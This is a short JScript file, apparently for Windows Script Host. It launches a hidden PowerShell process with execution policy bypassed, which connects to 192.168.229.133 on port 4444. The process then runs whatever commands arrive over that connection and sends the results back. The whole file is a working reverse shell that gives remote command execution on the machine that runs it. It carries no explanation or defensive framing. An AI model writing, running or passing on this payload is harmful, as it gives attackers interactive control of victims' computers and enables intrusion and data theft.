var shell = new ActiveXObject("WScript.Shell");
var ip = "192.168.229.133";
var port = 4444;
var cmd = "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object System.Net.Sockets.TCPClient('" + ip + "'," + port + ");$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()\"";
shell.Run(cmd, 0, false);
